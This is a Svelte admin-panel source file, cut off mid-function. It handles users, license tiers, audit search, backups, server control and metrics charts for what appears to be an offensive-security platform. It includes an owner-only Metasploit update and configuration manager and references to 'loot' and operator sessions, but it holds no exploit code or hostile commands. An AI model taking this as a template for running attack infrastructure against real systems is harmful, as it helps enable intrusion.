<script>
  import { onMount } from 'svelte'
  import AdminServerConfig from '../components/admin/AdminServerConfig.svelte'
  import AdminBuildPolicy from '../components/admin/AdminBuildPolicy.svelte'
  import AdminOverview from '../components/admin/AdminOverview.svelte'
  import AdminAudit from '../components/admin/AdminAudit.svelte'
  import AdminUsers from '../components/admin/AdminUsers.svelte'
  import AdminMonitor from '../components/admin/AdminMonitor.svelte'
  import AdminBackups from '../components/admin/AdminBackups.svelte'
  import AdminSpokes from '../components/admin/AdminSpokes.svelte'
  import AdminTiers from '../components/admin/AdminTiers.svelte'
  import AdminArchives from '../components/admin/AdminArchives.svelte'
  import { api, apiJson } from '../lib/api.js'
  import { fetchDownload, fmtTs } from '../lib/utils.js'
  import {
    healthColor, fmtUptime, fmtBytesRate, whLogColor, inviteUrl,
    sectionToHash as _sectionToHash, hashToSection as _hashToSection,
  } from '../lib/admin/format.js'
  import 'leaflet/dist/leaflet.css'
  import 'maplibre-gl/dist/maplibre-gl.css'

  let adminSection = 'overview'

  function setSection(sec, { pushHash = true } = {}) {
    if (adminSection === 'buildpolicy' && sec !== 'buildpolicy' && leafletMap) {
      try { leafletMap.remove() } catch {}
      leafletMap = null
      if (glMap) { try { glMap.remove() } catch {} glMap = null }
    }
    adminSection = sec
    if (pushHash) window.location.hash = _sectionToHash(sec, null, bpTab)
    if (sec === 'users')        { load() }
    if (sec === 'audit')        { liveUnread = 0; loadAuditArchives(); loadLoot(); searchAudit() }
    if (sec === 'buildpolicy')  { switchBpTab(bpTab) }
    if (sec === 'tiers')        { loadCapabilities() }
    if (sec === 'backups')      { loadBackups(); loadBackupSchedule(); loadBackupRetention(); loadBackupRemote() }
    if (sec === 'serverconfig') { loadAnnouncements(); loadWebhooks(); loadGroups(); loadIpRules(); loadPwPolicy(); loadApiKeys(); loadServerConfig(); loadAlertRules() }
    if (sec === 'monitor')      { loadMetrics() }
  }

  function _syncFromHash() {
    const h = window.location.hash
    if (!h.startsWith('#/admin')) return
    const { sec, bp } = _hashToSection(h)
    if (sec !== adminSection) setSection(sec, { pushHash: false })
    if (sec === 'buildpolicy' && bp && bp !== bpTab) switchBpTab(bp)
  }

  let users = []
  let stats = null
  let loading = true
  let error = ''
  let actionMsg = ''

  let userSearchQ = localStorage.getItem('grvkt_admin_user_q') || ''
  $: { localStorage.setItem('grvkt_admin_user_q', userSearchQ) }
  $: { localStorage.setItem('grvkt_admin_tag_q', tagFilter) }
  $: filteredUsers = users.filter(u => {
    if (userSearchQ.trim()) {
      const q = userSearchQ.toLowerCase()
      const textMatch = (u.username || '').toLowerCase().includes(q)
        || (u.discord_username || '').toLowerCase().includes(q)
        || (u.role || '').toLowerCase().includes(q)
        || (u.id || '').toLowerCase().includes(q)
      if (!textMatch) return false
    }
    if (tagFilter.trim()) {
      const tf = tagFilter.trim().toLowerCase()
      if (!(u.tags || []).some(t => t.toLowerCase().includes(tf))) return false
    }
    return true
  })

  let auditAnomalyOnly = false
  $: auditAnomalyMap = buildAnomalyMap(auditResults)
  $: displayedAuditResults = auditAnomalyOnly
    ? auditResults.filter(r => auditAnomalyMap.has(r.id))
    : auditResults

  function buildAnomalyMap(rows) {
    const map = new Map()
    const ipCounts = {}
    const userIps = {}
    for (const r of rows) {
      if (r.ip) ipCounts[r.ip] = (ipCounts[r.ip] || 0) + 1
      if (r.user_id && r.ip) {
        if (!userIps[r.user_id]) userIps[r.user_id] = new Set()
        userIps[r.user_id].add(r.ip)
      }
    }
    const allIpsByUser = {}
    for (const r of rows) {
      if (r.user_id && r.ip) {
        if (!allIpsByUser[r.user_id]) allIpsByUser[r.user_id] = []
        allIpsByUser[r.user_id].push(r.ip)
      }
    }
    const commonIpByUser = {}
    for (const [uid, ips] of Object.entries(allIpsByUser)) {
      const freq = {}
      for (const ip of ips) freq[ip] = (freq[ip] || 0) + 1
      commonIpByUser[uid] = Object.entries(freq).sort((a,b) => b[1]-a[1])[0]?.[0]
    }
    for (const r of rows) {
      const reasons = []
      if (r.action === 'login_fail') reasons.push({ level: 'warn', reason: 'Login failure' })
      if ((r.action || '').match(/delete|wipe|kill|destroy/i)) reasons.push({ level: 'danger', reason: 'Destructive action' })
      if (r.ip && ipCounts[r.ip] >= 5) reasons.push({ level: 'warn', reason: `IP repeated ×${ipCounts[r.ip]}` })
      if (r.created_at) {
        const h = new Date(r.created_at * 1000).getHours()
        if (h >= 0 && h < 4) reasons.push({ level: 'warn', reason: 'Unusual hours (00-04)' })
      }
      if (r.user_id && r.ip && commonIpByUser[r.user_id] && r.ip !== commonIpByUser[r.user_id] && (allIpsByUser[r.user_id] || []).length > 2) {
        reasons.push({ level: 'warn', reason: 'New IP for this user' })
      }
      if (reasons.length > 0) {
        const level = reasons.some(x => x.level === 'danger') ? 'danger' : 'warn'
        map.set(r.id, { level, reason: reasons.map(x => x.reason).join(' · ') })
      }
    }
    return map
  }

  let quickActionMsg = ''
  async function quickBackup() {
    quickActionMsg = 'Creating backup…'
    try {
      await apiJson('/api/admin/backups', { method: 'POST' })
      quickActionMsg = 'Backup created.'
    } catch(e) { quickActionMsg = e.error || 'Backup failed' }
    setTimeout(() => { quickActionMsg = '' }, 3000)
  }

  let extendUserId = null
  let extendDays = 30

  // Bulk user operations
  let bulkSelected = new Set()
  let bulkUserAction = 'suspend'
  let bulkExtendDays = 30
  let bulkRunning = false
  let bulkTier = 'basic'
  let bulkMsgText = ''
  let bulkMsgType = 'info'

  // License creation
  let licTier = 'basic'
  let licTemplate = ''
  let licDays = 30
  let licSeats = 1
  let licDiscordId = ''
  let licDiscordUsername = ''
  let licUsername = ''
  let licGeneratedKey = ''
  let licCreating = false
  let detailGrantExpanded = false
  let detailGrantTier = 'basic'
  let detailGrantDays = 30
  let detailGrantBusy = false
  let detailGrantMsg = ''

  // User creation
  let newUsername = ''
  let newPassword = ''
  let newDiscordId = ''
  let newRole = 'user'
  let userCreating = false

  // User detail panel
  let detailUser = null
  let statusChanging = false
  let statusMsg = ''
  let changingTier = false
  let newTier = ''
  let newTemplate = ''
  let tierChangeMsg = ''
  let detailLoading = false
  let permDefaults = null
  let loginHistoryFull = []
  let loginHistoryLoading = false
  let loginHistoryLimit = 50
  let twoFaStatus = null
  let twoFaLoading = false
  let twoFaMsg = ''
  let tagInput = ''
  let tagAdding = false
  let tagFilter = localStorage.getItem('grvkt_admin_tag_q') || ''

  // Permission editor state
  let permEdit = null
  let permSaving = false
  let permMsg = ''
  let permDirty = false
  let permVer = 0
  let portInput = ''
  let grpEditId = null
  let activityLimit = 20

  // Notes
  let noteText = ''

  // Kill switch
  let killOpen = false
  let killMode = 'drop'
  let killPassword = ''
  let killExecuting = false
  let killResult = null

  // Activity feed
  let activityFeed = []
  let activityLoading = false
  let activityFilter = ''
  let activityTypeFilter = 'all'

  // Audit retention
  let auditArchives = []
  let auditArchivesLoading = false
  let retentionRunning = false

  async function loadAuditArchives() {
    auditArchivesLoading = true
    try { auditArchives = await apiJson('/api/admin/audit-archives') } catch { auditArchives = [] }
    auditArchivesLoading = false
  }

  async function runRetentionNow() {
    retentionRunning = true
    try {
      const res = await apiJson('/api/admin/audit-retention/run', { method: 'POST' })
      actionMsg = `Retention ran: ${res.pruned} entries pruned`
      await loadAuditArchives()
    } catch (e) { actionMsg = e.error || 'Failed' }
    retentionRunning = false
  }

  let archiveNowRunning = false
  async function archiveNow() {
    archiveNowRunning = true
    try {
      const res = await apiJson('/api/admin/audit-archives/create', { method: 'POST' })
      if (res.count === 0) {
        actionMsg = 'No audit entries to archive'
      } else {
        actionMsg = `Archived ${res.count} entries → ${res.filename}`
        await loadAuditArchives()
      }
    } catch (e) { actionMsg = e.error || 'Archive failed' }
    archiveNowRunning = false
  }

  async function downloadArchive(filename) {
    try {
      await fetchDownload(`/api/admin/audit-archives/${filename}/download`, filename)
    } catch (e) { actionMsg = 'Download failed' }
  }

  async function deleteArchive(filename) {
    if (!await askConfirm({ title: 'Delete Archive', message: `Delete archive ${filename}?`, danger: true })) return
    try {
      await apiJson(`/api/admin/audit-archives/${filename}`, { method: 'DELETE' })
      await loadAuditArchives()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  // ── System resource monitor ──
let _metricsData = [];
let latestMetrics = null;
let hasMetrics = false;
let lastFetchTs = 0;
let metricsInterval = null;
let redrawPending = false;
let sampleCount = 0;
let metricsRange = 3600;
let metricsLoading = false;
let cpuCanvas, diskCanvas, netCanvas, dbCanvas, wsCanvas, reqCanvas;
let reqThreshold = 10;

function formatTimeLabel(ts, tsSpan) {
  const d = new Date(ts * 1000);
  const hh = d.getHours().toString().padStart(2, '0');
  const mm = d.getMinutes().toString().padStart(2, '0');
  const ss = d.getSeconds().toString().padStart(2, '0');

  if (tsSpan < 1) {
    const ms = Math.floor((ts % 1) * 1000).toString().padStart(3, '0');
    return `${hh}:${mm}:${ss}.${ms}`;
  } else if (tsSpan < 10) {
    const ds = Math.floor((ts % 1) * 10);
    return `${hh}:${mm}:${ss}.${ds}`;
  } else if (tsSpan < 60) {
    return `${hh}:${mm}:${ss}`;
  } else {
    return `${hh}:${mm}`;
  }
}

function sortMetricsData() {
  _metricsData.sort((a, b) => a.ts - b.ts);
}

async function loadFullMetrics() {
  metricsLoading = true
  try {
    _metricsData = await apiJson(`/api/admin/metrics/history?seconds=${metricsRange}`)
    sortMetricsData()
    if (_metricsData.length) {
      lastFetchTs = _metricsData[_metricsData.length - 1].ts
      latestMetrics = _metricsData[_metricsData.length - 1]
      sampleCount = _metricsData.length
      hasMetrics = true
    } else {
      hasMetrics = false
      sampleCount = 0
    }
  } catch {
    _metricsData = []
    hasMetrics = false
    sampleCount = 0
  }
  metricsLoading = false
  if (_metricsData.length) {
    await tick()
    requestAnimationFrame(drawAllMetrics)
  }
}

function loadMetrics() {
  loadFullMetrics();
}

let serverStopping = false
let serverStopMsg = ''
let serverRestarting = false
let serverRestartMsg = ''
let serverDraining = false
let serverDrainLoading = false
let serverDrainMsg = ''

// Generic confirmation modal (pattern from 10.7)
let confirmModal = null
function askConfirm(opts) {
  return new Promise(resolve => { confirmModal = { ...opts, resolve } })
}
function _resolveConfirm(val) { if (confirmModal) { confirmModal.resolve(val); confirmModal = null } }

/* ── MSF manager (owner only) ── */
let msfActionMsg = ''
let msfUpdateAvailable = false
let msfUpdating = false
let msfConfigPass = ''
let msfAdminPassSet = false
let msfConfigPath = ''
let msfCfgMsg = ''


async function msfCheckUpdate() {
  msfUpdating = true; msfActionMsg = 'Checking…'
  try {
    const r = await fetch('/api/admin/msf/check-update', )
    const d = await r.json()
    msfUpdateAvailable = !!d.available
    msfActionMsg = d.available ? `Update available: ${d.latest || ''}` : 'Already up to date'
  } catch (e) { msfActionMsg = 'Error: ' + e }
  msfUpdating = false
}

async function msfUpdate() {
  if (!await askConfirm({ title: 'Run msfupdate', message: 'Run msfupdate? This may take a few minutes.' })) return
  msfUpdating = true; msfActionMsg = 'Updating…'
  try {
    await fetch('/api/admin/msf/update', { method: 'POST' })
    msfActionMsg = 'Update started in background. Check back in a minute.'
  } catch (e) { msfActionMsg = 'Error: ' + e }
  msfUpdating = false
}

async function loadMsfConfig() {
  try {
    const r = await fetch('/api/admin/msf/config', )
    if (r.ok) { const d = await r.json(); msfAdminPassSet = !!d.admin_pass_set; msfConfigPath = d.msf_path || '/opt/metasploit' }
  } catch {}
}

async function saveMsfConfig() {
  msfCfgMsg = 'Saving…'
  try {
    // An empty password means "keep the generated one"; typing one rotates it.
    const body = { msf_path: msfConfigPath }
    if (msfConfigPass) body.msf_pass = msfConfigPass
    const r = await fetch('/api/admin/msf/config', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) })
    const d = await r.json()
    msfCfgMsg = d.ok ? 'Saved.' : (d.detail || 'Error')
  } catch (e) { msfCfgMsg = 'Error: ' + e }
}

async function stopServer() {
  const ok = await askConfirm({
    title: 'Stop Server',
    message: 'Stop the server and disable auto-start on reboot? This will disconnect all sessions.',
    confirmLabel: 'STOP SERVER',
    danger: true,
  })
  if (!ok) return
  serverStopping = true; serverStopMsg = ''
  try {
    const r = await apiJson('/api/admin/server/stop', { method: 'POST' })
    serverStopMsg = r.service_disabled
      ? `Server stopping — service "${r.service_name}" disabled (will not auto-start on reboot)`
      : 'Server stopping — no systemd service configured, process will exit'
  } catch (e) {
    serverStopMsg = e.error || 'Failed to stop server'
    serverStopping = false
  }
}

async function restartServer() {
  const ok = await askConfirm({
    title: 'Restart Server',
    message: 'Gracefully restart the server process? Systemd will bring it back up automatically. In-flight requests will complete first.',
    confirmLabel: 'RESTART',
    danger: true,
  })
  if (!ok) return
  serverRestarting = true; serverRestartMsg = ''
  try {
    await apiJson('/api/admin/server/restart', { method: 'POST' })
    serverRestartMsg = 'Restarting — reconnect in a few seconds'
  } catch (e) {
    serverRestartMsg = e.error || 'Failed to restart'
    serverRestarting = false
  }
}

async function loadDrainStatus() {
  try {
    const r = await apiJson('/api/admin/server/drain')
    serverDraining = r.draining
  } catch {}
}

async function toggleDrain() {
  const enabling = !serverDraining
  const ok = await askConfirm({
    title: enabling ? 'Enable Drain Mode' : 'Disable Drain Mode',
    message: enabling
      ? 'Drain mode stops accepting new operator API requests while allowing current sessions to finish. Admin/owner access is unaffected.'
      : 'Disable drain mode and resume accepting requests?',
    confirmLabel: enabling ? 'ENABLE DRAIN' : 'DISABLE DRAIN',
    danger: enabling,
  })
  if (!ok) return
  serverDrainLoading = true; serverDrainMsg = ''
  try {
    const r = await apiJson('/api/admin/server/drain', { method: 'POST', body: JSON.stringify({ enabled: enabling }) })
    serverDraining = r.draining
    serverDrainMsg = serverDraining ? 'Drain enabled — new operator requests blocked' : 'Drain disabled — accepting requests normally'
  } catch (e) {
    serverDrainMsg = e.error || 'Failed to update drain state'
  }
  serverDrainLoading = false
}


async function fetchNewMetrics() {
  if (!lastFetchTs) {
    await loadFullMetrics()
    return
  }
  try {
    const newPoints = await apiJson(`/api/admin/metrics/history?seconds=${metricsRange}&since=${lastFetchTs}`)
    if (newPoints.length) {
      _metricsData.push(...newPoints)

      const cutoff = Date.now() / 1000 - metricsRange
      let i = 0
      while (i < _metricsData.length) {
        if (_metricsData[i].ts < cutoff) {
          _metricsData.splice(i, 1)
        } else {
          i++
        }
      }

      sortMetricsData();

      if (_metricsData.length) {
        lastFetchTs = _metricsData[_metricsData.length - 1].ts
        latestMetrics = _metricsData[_metricsData.length - 1]
        sampleCount = _metricsData.length
        hasMetrics = true

        if (!redrawPending) {
          redrawPending = true
          requestAnimationFrame(() => {
            try {
              drawAllMetrics()
            } finally {
              redrawPending = false
            }
          })
        }
      }
    }
  } catch {}
}

function drawMetricChart(canvas, datasets, { yMax = null, colors, yFormat = v => v.toFixed(0), threshold = null, thresholdColor = '#ff3b3b' }) {
  if (!canvas || !canvas.parentElement) return

  const dpr = window.devicePixelRatio || 1
  // Fit the chart to the content box of its parent, not its border box.
  const parentStyle = getComputedStyle(canvas.parentElement)
  const innerWidth = canvas.parentElement.clientWidth
    - parseFloat(parentStyle.paddingLeft || 0)
    - parseFloat(parentStyle.paddingRight || 0)
  const W = Math.max(300, innerWidth)
  const H = 190

  canvas.width = W * dpr
  canvas.height = H * dpr
  canvas.style.width = W + 'px'
  canvas.style.height = H + 'px'

  const ctx = canvas.getContext('2d')
  ctx.scale(dpr, dpr)
  ctx.clearRect(0, 0, W, H)

  const allTs = datasets.flatMap(d => d.values.map(p => p.ts))
  const allV  = datasets.flatMap(d => d.values.map(p => p.v))

  if (!allTs.length) {
    ctx.fillStyle = '#444'
    ctx.font = '10px monospace'
    ctx.textAlign = 'center'
    ctx.fillText('no data', W / 2, H / 2)
    return
  }

  const padL = 62, padR = 18, padT = 14, padB = 28
  const plotW = W - padL - padR
  const plotH = H - padT - padB

  const minTs = Math.min(...allTs)
  const maxTs = Math.max(...allTs)
  const rawMax = Math.max(...allV)
  const effMax = yMax !== null ? yMax : (rawMax > 0 ? rawMax * 1.2 : 1)
  let tsSpan = maxTs - minTs
  if (tsSpan < 1) tsSpan = 1

  const X = ts => padL + ((ts - minTs) / tsSpan) * plotW
  const Y = v  => padT + (1 - Math.min(v, effMax) / effMax) * plotH

  // Y gridlines + labels
  const nY = 4
  for (let i = 0; i <= nY; i++) {
    const gy = padT + (i / nY) * plotH
    const gv = effMax * (1 - i / nY)
    ctx.strokeStyle = 'rgba(255,255,255,0.05)'
    ctx.lineWidth = 1
    ctx.setLineDash([3, 5])
    ctx.beginPath(); ctx.moveTo(padL, gy); ctx.lineTo(padL + plotW, gy); ctx.stroke()
    ctx.setLineDash([])
    ctx.fillStyle = '#4a4a5a'
    ctx.font = '9px monospace'
    ctx.textAlign = 'right'
    ctx.fillText(yFormat(gv), padL - 5, gy + 3)
  }

  // X gridlines + time labels
  const nX = Math.max(2, Math.min(8, Math.floor(plotW / 90)))
  for (let i = 0; i <= nX; i++) {
    const ts = minTs + (i / nX) * tsSpan
    const gx = X(ts)
    ctx.strokeStyle = 'rgba(255,255,255,0.04)'
    ctx.lineWidth = 1
    ctx.setLineDash([3, 5])
    ctx.beginPath(); ctx.moveTo(gx, padT); ctx.lineTo(gx, padT + plotH); ctx.stroke()
    ctx.setLineDash([])

    let label
    try {
      label = formatTimeLabel(ts, tsSpan)
    } catch (_) {
      const d = new Date(ts * 1000)
      label = d.toTimeString().slice(0, 8)
    }

    ctx.fillStyle = '#4a4a5a'
    ctx.font = '9px monospace'
    ctx.textAlign = 'center'
    ctx.fillText(label, gx, H - padB + 14)
  }

  // Plot area border
  ctx.strokeStyle = 'rgba(255,255,255,0.08)'
  ctx.lineWidth = 1
  ctx.setLineDash([])
  ctx.strokeRect(padL, padT, plotW, plotH)

  // Clip to plot area
  ctx.save()
  ctx.beginPath()
  ctx.rect(padL, padT, plotW, plotH)
  ctx.clip()

  datasets.forEach((ds, idx) => {
    if (!ds.values.length) return
    const col = colors[idx % colors.length]

    // Area fill
    ctx.beginPath()
    const pts = ds.values
    ctx.moveTo(X(pts[0].ts), padT + plotH)
    pts.forEach(p => ctx.lineTo(X(p.ts), Y(p.v)))
    ctx.lineTo(X(pts[pts.length - 1].ts), padT + plotH)
    ctx.closePath()
    ctx.save()
    ctx.globalAlpha = 0.08
    ctx.fillStyle = col
    ctx.fill()
    ctx.restore()

    // Line
    ctx.beginPath()
    ds.values.forEach((p, i) => {
      const x = X(p.ts), y = Y(p.v)
      if (i === 0) ctx.moveTo(x, y); else ctx.lineTo(x, y)
    })
    ctx.strokeStyle = col
    ctx.lineWidth = 1.5
    ctx.lineJoin = 'round'
    ctx.stroke()
  })

  ctx.restore()

  // Legend
  let lx = padL + 10
  const ly = padT + 10
  datasets.forEach((ds, idx) => {
    const col = colors[idx % colors.length]
    ctx.fillStyle = col
    ctx.fillRect(lx, ly - 4, 14, 2)
    ctx.fillStyle = '#999'
    ctx.font = '9px monospace'
    ctx.textAlign = 'left'
    ctx.fillText(ds.label, lx + 18, ly + 1)
    lx += 18 + ctx.measureText(ds.label).width + 14
  })

  // Threshold line
  if (threshold != null && threshold > 0 && threshold <= effMax) {
    const ty = Y(threshold)
    ctx.save()
    ctx.strokeStyle = thresholdColor
    ctx.lineWidth = 1
    ctx.setLineDash([4, 4])
    ctx.beginPath()
    ctx.moveTo(padL, ty)
    ctx.lineTo(padL + plotW, ty)
    ctx.stroke()
    ctx.setLineDash([])
    ctx.fillStyle = thresholdColor
    ctx.font = '9px monospace'
    ctx.textAlign = 'right'
    ctx.fillText(`⚠ ${yFormat(threshold)}`, padL - 5, ty + 3)
    ctx.restore()
  }
}

function drawAllMetrics() {
  if (adminSection !== 'monitor' || !_metricsData.length) return

  const cpuValues = _metricsData
    .filter(m => Number.isFinite(Number(m.cpu)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.cpu) }))

  const memValues = _metricsData
    .filter(m => Number.isFinite(Number(m.mem_pct)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.mem_pct) }))

  const diskReadValues = _metricsData
    .filter(m => Number.isFinite(Number(m.disk_r)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.disk_r) }))

  const diskWriteValues = _metricsData
    .filter(m => Number.isFinite(Number(m.disk_w)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.disk_w) }))

  const netRecvValues = _metricsData
    .filter(m => Number.isFinite(Number(m.net_r)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.net_r) }))

  const netSentValues = _metricsData
    .filter(m => Number.isFinite(Number(m.net_s)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.net_s) }))

  drawMetricChart(
    cpuCanvas,
    [
      { label: 'CPU', values: cpuValues },
      ...(memValues.length ? [{ label: 'RAM', values: memValues }] : [])
    ],
    {
      yMax: 100,
      colors: ['#00d4ff', '#f472b6'],
      yFormat: v => `${v.toFixed(0)}%`
    }
  )

  drawMetricChart(
    diskCanvas,
    [
      { label: 'READ', values: diskReadValues },
      { label: 'WRITE', values: diskWriteValues }
    ],
    {
      colors: ['#00ff88', '#ff6b35'],
      yFormat: fmtBytesRate
    }
  )

  drawMetricChart(
    netCanvas,
    [
      { label: 'RECV', values: netRecvValues },
      { label: 'SENT', values: netSentValues }
    ],
    {
      colors: ['#a78bfa', '#f59e0b'],
      yFormat: fmtBytesRate
    }
  )

  const dbSizeValues = _metricsData
    .filter(m => Number.isFinite(Number(m.db_size_mb)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.db_size_mb) }))

  const wsConnValues = _metricsData
    .filter(m => Number.isFinite(Number(m.ws_conn)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.ws_conn) }))

  drawMetricChart(
    dbCanvas,
    [{ label: 'DB SIZE (MB)', values: dbSizeValues }],
    {
      colors: ['#34d399'],
      yFormat: v => v.toFixed(2) + ' MB'
    }
  )

  drawMetricChart(
    wsCanvas,
    [{ label: 'WS CONN', values: wsConnValues }],
    {
      colors: ['#fb923c'],
      yFormat: v => v.toFixed(0)
    }
  )

  const reqRateValues = _metricsData
    .filter(m => Number.isFinite(Number(m.req_rate)))
    .map(m => ({ ts: Number(m.ts), v: Number(m.req_rate) }))

  drawMetricChart(
    reqCanvas,
    [{ label: 'API REQ/s', values: reqRateValues }],
    {
      colors: ['#e879f9'],
      yFormat: v => v.toFixed(1) + ' r/s',
      threshold: reqThreshold,
    }
  )
}

let metricsResizeObserver = null

  // ── Alert thresholds ──
  let alertThresholds = []
  let atLoading = false
  let atLabel = '', atMetric = 'cpu', atOperator = 'gt', atValue = 80, atDurationS = 0, atWebhookId = ''
  let atMsg = ''

  const AT_METRICS = [
    { value: 'cpu',        label: 'CPU %' },
    { value: 'mem_pct',    label: 'RAM %' },
    { value: 'disk_r',     label: 'Disk Read (B/s)' },
    { value: 'disk_w',     label: 'Disk Write (B/s)' },
    { value: 'net_r',      label: 'Net Recv (B/s)' },
    { value: 'net_s',      label: 'Net Sent (B/s)' },
    { value: 'db_size_mb', label: 'DB Size (MB)' },
    { value: 'req_rate',   label: 'API REQ/s' },
  ]

  async function loadAlertThresholds() {
    atLoading = true
    try { alertThresholds = await apiJson('/api/admin/alert-thresholds') } catch { alertThresholds = [] }
    atLoading = false
  }

  async function createAlertThreshold() {
    if (!atLabel.trim()) { atMsg = 'Label required'; return }
    atMsg = ''
    try {
      const body = { label: atLabel.trim(), metric: atMetric, operator: atOperator,
                     value: Number(atValue), duration_s: Number(atDurationS),
                     webhook_id: atWebhookId || null }
      await apiJson('/api/admin/alert-thresholds', { method: 'POST', body: JSON.stringify(body) })
      atLabel = ''; atMsg = 'Created'
      await loadAlertThresholds()
    } catch (e) { atMsg = e.error || 'Failed' }
  }

  async function toggleAlertThreshold(t) {
    try {
      await apiJson(`/api/admin/alert-thresholds/${t.id}`, { method: 'PATCH', body: JSON.stringify({ enabled: t.enabled ? 0 : 1 }) })
      await loadAlertThresholds()
    } catch {}
  }

  async function deleteAlertThreshold(id) {
    const ok = await askConfirm({ title: 'Delete Threshold', message: 'Delete this alert threshold?', danger: true })
    if (!ok) return
    try { await apiJson(`/api/admin/alert-thresholds/${id}`, { method: 'DELETE' }); await loadAlertThresholds() } catch {}
  }

  function fmtThresholdVal(metric, val) {
    if (metric === 'cpu' || metric === 'mem_pct') return val + '%'
    if (metric === 'db_size_mb') return val + ' MB'
    if (metric === 'req_rate') return val + ' r/s'
    return fmtBytesRate(val)
  }

  // ── Server error log viewer ──
  let serverLogs = []
  let serverLogsLoading = false
  let serverLogsLevel = 'warning'
  let serverLogsViewed = new Set()  // client-side "seen" tracking (by ts+msg key)
  let serverLogsInterval = null

  function _logKey(e) { return `${e.ts}:${e.msg}` }

  async function loadServerLogs() {
    serverLogsLoading = true
    try {
      const rows = await apiJson(`/api/admin/logs?limit=100&level=${serverLogsLevel}`)
      serverLogs = rows
    } catch { serverLogs = [] }
    serverLogsLoading = false
  }

  function clearViewedLogs() {
    serverLogs.forEach(e => serverLogsViewed.add(_logKey(e)))
    serverLogsViewed = serverLogsViewed  // trigger reactivity
    serverLogs = [...serverLogs]
  }

  // Activity heatmap
  let heatmapGrid = null
  let heatmapLoading = false
  let heatmapDays = 30
  let heatmapUserId = ''
  let heatmapCanvas
  let heatmapDrillDow = null
  let heatmapDrillHour = null
  let heatmapDrillResults = []
  let heatmapDrillLoading = false

  const HEATMAP_DAYS_LABELS = ['Mon','Tue','Wed','Thu','Fri','Sat','Sun']
  const HM_LEFT = 32, HM_TOP = 18, HM_CW = 28, HM_CH = 20, HM_GAP = 2

  async function loadHeatmap() {
    heatmapLoading = true
    try {
      let url = `/api/admin/activity-heatmap?days=${heatmapDays}`
      if (heatmapUserId) url += `&user_id=${heatmapUserId}`
      const res = await apiJson(url)
      heatmapGrid = res.grid
      requestAnimationFrame(drawHeatmap)
    } catch { heatmapGrid = null }
    heatmapLoading = false
  }

  function drawHeatmap() {
    if (!heatmapCanvas || !heatmapGrid) return
    const ctx = heatmapCanvas.getContext('2d')
    const dpr = window.devicePixelRatio || 1
    const w = HM_LEFT + 24 * (HM_CW + HM_GAP)
    const h = HM_TOP  +  7 * (HM_CH + HM_GAP)
    heatmapCanvas.width  = w * dpr
    heatmapCanvas.height = h * dpr
    heatmapCanvas.style.width  = w + 'px'
    heatmapCanvas.style.height = h + 'px'
    ctx.scale(dpr, dpr)
    ctx.clearRect(0, 0, w, h)

    let max = 1
    for (const row of heatmapGrid) for (const v of row) if (v > max) max = v

    ctx.font = '9px monospace'
    ctx.fillStyle = '#888'
    ctx.textAlign = 'center'
    for (let hr = 0; hr < 24; hr++) {
      ctx.fillText(String(hr).padStart(2, '0'), HM_LEFT + hr * (HM_CW + HM_GAP) + HM_CW / 2, HM_TOP - 5)
    }
    ctx.textAlign = 'right'
    for (let d = 0; d < 7; d++) {
      ctx.fillText(HEATMAP_DAYS_LABELS[d], HM_LEFT - 4, HM_TOP + d * (HM_CH + HM_GAP) + HM_CH / 2 + 3)
    }

    for (let d = 0; d < 7; d++) {
      for (let hr = 0; hr < 24; hr++) {
        const v = heatmapGrid[d][hr]
        const t = v / max
        const x = HM_LEFT + hr * (HM_CW + HM_GAP)
        const y = HM_TOP  +  d * (HM_CH + HM_GAP)
        if (v === 0) {
          ctx.fillStyle = 'rgba(255,255,255,0.04)'
        } else {
          const g = Math.round(80 + t * 175)
          ctx.fillStyle = `rgba(0, ${g}, 60, ${0.3 + t * 0.7})`
        }
        ctx.fillRect(x, y, HM_CW, HM_CH)
        if (v > 0) {
          ctx.fillStyle = t > 0.5 ? '#fff' : '#aaa'
          ctx.font = '8px monospace'
          ctx.textAlign = 'center'
          ctx.fillText(v, x + HM_CW / 2, y + HM_CH / 2 + 3)
        }
        // Highlight selected cell
        if (d === heatmapDrillDow && hr === heatmapDrillHour) {
          ctx.strokeStyle = '#fff'
          ctx.lineWidth = 1.5
          ctx.strokeRect(x + 0.75, y + 0.75, HM_CW - 1.5, HM_CH - 1.5)
        }
      }
    }
  }

  function onHeatmapClick(e) {
    if (!heatmapCanvas || !heatmapGrid) return
    const rect = heatmapCanvas.getBoundingClientRect()
    const x = e.clientX - rect.left
    const y = e.clientY - rect.top
    const hr = Math.floor((x - HM_LEFT) / (HM_CW + HM_GAP))
    const d  = Math.floor((y - HM_TOP)  / (HM_CH + HM_GAP))
    if (hr >= 0 && hr < 24 && d >= 0 && d < 7) {
      if (heatmapDrillDow === d && heatmapDrillHour === hr) {
        // clicking same cell clears drill-down
        heatmapDrillDow = null; heatmapDrillHour = null; heatmapDrillResults = []
      } else {
        heatmapDrillDow = d; heatmapDrillHour = hr
        loadHeatmapDrill()
      }
      requestAnimationFrame(drawHeatmap)
    }
  }

  async function loadHeatmapDrill() {
    if (heatmapDrillDow === null || heatmapDrillHour === null) return
    heatmapDrillLoading = true
    try {
      const since = Math.floor(Date.now() / 1000) - heatmapDays * 86400
      const p = new URLSearchParams({ limit: '200', dow: heatmapDrillDow, hour: heatmapDrillHour, since })
      if (heatmapUserId) p.set('user_id', heatmapUserId)
      heatmapDrillResults = await apiJson(`/api/admin/audit?${p}`)
    } catch { heatmapDrillResults = [] }
    heatmapDrillLoading = false
  }

  // Audit search
  let auditResults = []
  let auditLoading = false
  let auditQuery = ''
  let auditUserFilter = ''
  let auditActionFilter = ''
  let auditIpFilter = ''
  let auditSince = ''
  let auditUntil = ''
  let auditSearched = false

  // Saved audit search presets
  let auditPresets = (() => {
    try { return JSON.parse(localStorage.getItem('grvkt_audit_presets') || '[]') } catch { return [] }
  })()
  let auditPresetNameInput = ''
  let auditPresetSaving = false

  function saveAuditPresets() {
    try { localStorage.setItem('grvkt_audit_presets', JSON.stringify(auditPresets)) } catch {}
  }

  function saveAuditPreset() {
    const name = auditPresetNameInput.trim()
    if (!name) return
    if (auditPresets.length >= 10) auditPresets = auditPresets.slice(0, 9)
